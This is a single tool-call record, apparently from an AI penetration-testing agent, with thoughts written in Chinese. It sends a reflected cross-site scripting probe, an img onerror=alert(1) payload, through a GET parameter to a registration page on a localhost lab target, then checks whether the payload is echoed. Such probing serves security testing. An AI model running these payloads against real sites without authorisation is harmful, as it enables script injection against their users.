# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试注册页GET参数注入img onerror payload

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查GET参数注入img标签是否被原样回显","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32790/accounts/register/step1\", \"method\": \"GET\", \"query-params\": \"name=\\\"\u003e\u003cimg src=x onerror=alert(1)\u003e\u0026password=testpass1234\", \"redirect-times\": 0, \"keyword\": \"\u003cimg\", \"regexp-match\": \"\u003cimg src=x onerror=alert\\\\(1\\\\)\u003e|\u003cscript\u003ealert\\\\(document\\\\.domain\\\\)\u003c/script\u003e|Content-Security-Policy|X-XSS-Protection\", \"show-request\": \"yes\", \"timeout\": 10, \"https\": \"auto\"}","human_readable_thought":"测试注册页GET参数注入img onerror payload","identifier":"reg_xss_get_img_test","next_movements":[{"id":"reg_xss_get_img","op":"doing"}]}
```

